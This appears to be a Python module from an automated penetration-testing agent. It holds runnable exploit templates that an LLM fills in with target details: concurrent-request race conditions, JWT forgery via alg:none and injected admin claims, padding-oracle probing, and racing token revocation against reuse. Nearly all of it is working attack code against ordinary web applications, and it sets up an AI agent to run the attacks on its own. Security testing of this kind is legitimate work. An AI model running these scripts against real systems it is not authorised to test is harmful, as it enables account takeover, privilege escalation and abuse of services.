"""
Script Templates — Pre-built exploit snippets for chain execution.

Small Python scripts (<50 lines each) that the LLM can customize at runtime
by substituting placeholder parameters. Executed as subprocesses inside the
agent container (already sandboxed in K8s with NetworkPolicy).
"""

SCRIPT_TEMPLATES = {
    "race_condition": {
        "name": "Concurrent Request Race Condition",
        "description": "Sends N identical requests concurrently to exploit TOCTOU vulnerabilities",
        "language": "python",
        "template": '''
import asyncio
import json
import urllib.request
import urllib.error
import concurrent.futures

def send_request(url, method, headers, body, index):
    """Send a single request."""
    try:
        data = json.dumps(body).encode() if body else None
        req = urllib.request.Request(url, data=data, method=method)
        if headers:
            for k, v in headers.items():
                req.add_header(k, v)
        if data:
            req.add_header("Content-Type", "application/json")
        with urllib.request.urlopen(req, timeout=10) as resp:
            return {"index": index, "status": resp.status, "body": resp.read().decode()[:500]}
    except urllib.error.HTTPError as e:
        return {"index": index, "status": e.code, "body": e.read().decode()[:500]}
    except Exception as e:
        return {"index": index, "error": str(e)}

url = "TARGET_URL"
method = "METHOD"
headers = HEADERS
body = BODY
count = COUNT

with concurrent.futures.ThreadPoolExecutor(max_workers=count) as executor:
    futures = [executor.submit(send_request, url, method, headers, body, i) for i in range(count)]
    results = [f.result() for f in concurrent.futures.as_completed(futures)]

results.sort(key=lambda r: r.get("index", 0))
success_count = sum(1 for r in results if r.get("status") in (200, 201, 204))
print(json.dumps({
    "success_count": success_count,
    "total": count,
    "race_detected": success_count > 1,
    "results": results,
}, indent=2))
''',
        "parameters": ["url", "method", "headers", "body", "count"],
        "defaults": {"method": "POST", "headers": {}, "body": {}, "count": 10},
    },

    "jwt_confusion": {
        "name": "JWT Algorithm Confusion Attack",
        "description": "Tests alg:none, HS256/RS256 confusion, and claim manipulation",
        "language": "python",
        "template": '''
import base64
import json

def b64url_encode(data):
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

def b64url_decode(data):
    padding = 4 - len(data) % 4
    data += "=" * padding
    return base64.urlsafe_b64decode(data)

def decode_jwt(token):
    """Decode JWT without verification."""
    parts = token.split(".")
    if len(parts) < 2:
        return None, None
    header = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))
    return header, payload

def forge_none_alg(token):
    """Set alg to none, remove signature."""
    parts = token.split(".")
    header = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))
    header["alg"] = "none"
    new_header = b64url_encode(json.dumps(header).encode())
    new_payload = b64url_encode(json.dumps(payload).encode())
    return f"{new_header}.{new_payload}."

def forge_admin_claims(token, overrides):
    """Modify claims (e.g., role -> admin) keeping same alg."""
    parts = token.split(".")
    payload = json.loads(b64url_decode(parts[1]))
    payload.update(overrides)
    new_payload = b64url_encode(json.dumps(payload).encode())
    return f"{parts[0]}.{new_payload}.{parts[2]}"

original = "ORIGINAL_TOKEN"
overrides = CLAIM_OVERRIDES

header, payload = decode_jwt(original)
none_token = forge_none_alg(original)
admin_token = forge_admin_claims(original, overrides)

print(json.dumps({
    "original_header": header,
    "original_payload": payload,
    "none_alg_token": none_token,
    "admin_claims_token": admin_token,
    "forged_tokens": [none_token, admin_token],
}, indent=2))
''',
        "parameters": ["original_token", "claim_overrides"],
        "defaults": {"claim_overrides": {"role": "admin", "admin": True}},
    },

    "padding_oracle": {
        "name": "Padding Oracle Detection",
        "description": "Detects padding oracle by measuring response differences on modified ciphertext",
        "language": "python",
        "template": '''
import json
import time
import urllib.request
import urllib.error

def test_padding_oracle(url, param_name, encrypted_value, block_size=16):
    """Test for padding oracle by flipping last byte of second-to-last block."""
    results = []
    try:
        original_bytes = bytes.fromhex(encrypted_value)
    except ValueError:
        original_bytes = encrypted_value.encode()

    # Test 16 byte values (enough to detect the oracle)
    for byte_val in range(0, 256, 16):
        modified = bytearray(original_bytes)
        flip_pos = len(modified) - block_size - 1
        if flip_pos >= 0:
            modified[flip_pos] = byte_val

        test_value = modified.hex()
        start = time.time()
        try:
            req = urllib.request.Request(f"{url}?{param_name}={test_value}")
            with urllib.request.urlopen(req, timeout=10) as resp:
                elapsed = time.time() - start
                results.append({
                    "byte": byte_val, "status": resp.status,
                    "length": len(resp.read()), "time_ms": round(elapsed * 1000),
                })
        except urllib.error.HTTPError as e:
            elapsed = time.time() - start
            results.append({
                "byte": byte_val, "status": e.code,
                "time_ms": round(elapsed * 1000),
            })
        except Exception as e:
            results.append({"byte": byte_val, "error": str(e)})

    statuses = set(r.get("status") for r in results if "status" in r)
    times = [r["time_ms"] for r in results if "time_ms" in r]
    timing_variance = max(times) - min(times) if times else 0

    print(json.dumps({
        "distinct_statuses": list(statuses),
        "timing_variance_ms": timing_variance,
        "oracle_likely": len(statuses) > 1 or timing_variance > 500,
        "results": results,
    }, indent=2))

url = "TARGET_URL"
param = "PARAM_NAME"
encrypted = "ENCRYPTED_VALUE"
test_padding_oracle(url, param, encrypted)
''',
        "parameters": ["url", "param_name", "encrypted_value"],
        "defaults": {},
    },

    "token_reuse": {
        "name": "Concurrent Session/Token Reuse Tester",
        "description": "Tests whether expired/revoked tokens are still accepted (race with revocation)",
        "language": "python",
        "template": '''
import concurrent.futures
import json
import urllib.request
import urllib.error

def send_authenticated(base_url, endpoint, token):
    """Send authenticated request."""
    try:
        req = urllib.request.Request(f"{base_url}{endpoint}")
        req.add_header("Authorization", f"Bearer {token}")
        with urllib.request.urlopen(req, timeout=10) as resp:
            return {"status": resp.status, "body": resp.read().decode()[:200]}
    except urllib.error.HTTPError as e:
        return {"status": e.code, "body": e.read().decode()[:200]}
    except Exception as e:
        return {"error": str(e)}

def revoke_token(base_url, endpoint, token):
    """Revoke the token."""
    try:
        req = urllib.request.Request(f"{base_url}{endpoint}", method="POST")
        req.add_header("Authorization", f"Bearer {token}")
        with urllib.request.urlopen(req, timeout=10) as resp:
            return {"status": resp.status}
    except urllib.error.HTTPError as e:
        return {"status": e.code}
    except Exception as e:
        return {"error": str(e)}

base_url = "BASE_URL"
token = "TOKEN"
revoke_ep = "REVOKE_ENDPOINT"
test_ep = "TEST_ENDPOINT"

# Pre-revoke: verify token works
pre = send_authenticated(base_url, test_ep, token)

# Race: revoke + test concurrently
with concurrent.futures.ThreadPoolExecutor(max_workers=6) as executor:
    revoke_future = executor.submit(revoke_token, base_url, revoke_ep, token)
    test_futures = [executor.submit(send_authenticated, base_url, test_ep, token) for _ in range(5)]
    revoke_result = revoke_future.result()
    post_results = [f.result() for f in test_futures]

accepted_after = sum(1 for r in post_results if r.get("status") in (200, 201))
print(json.dumps({
    "pre_revoke": pre,
    "revoke": revoke_result,
    "post_revoke": post_results,
    "token_reuse_detected": accepted_after > 0,
    "accepted_after_revoke": accepted_after,
}, indent=2))
''',
        "parameters": ["base_url", "token", "revoke_endpoint", "test_endpoint"],
        "defaults": {"revoke_endpoint": "/api/logout", "test_endpoint": "/api/me"},
    },
}
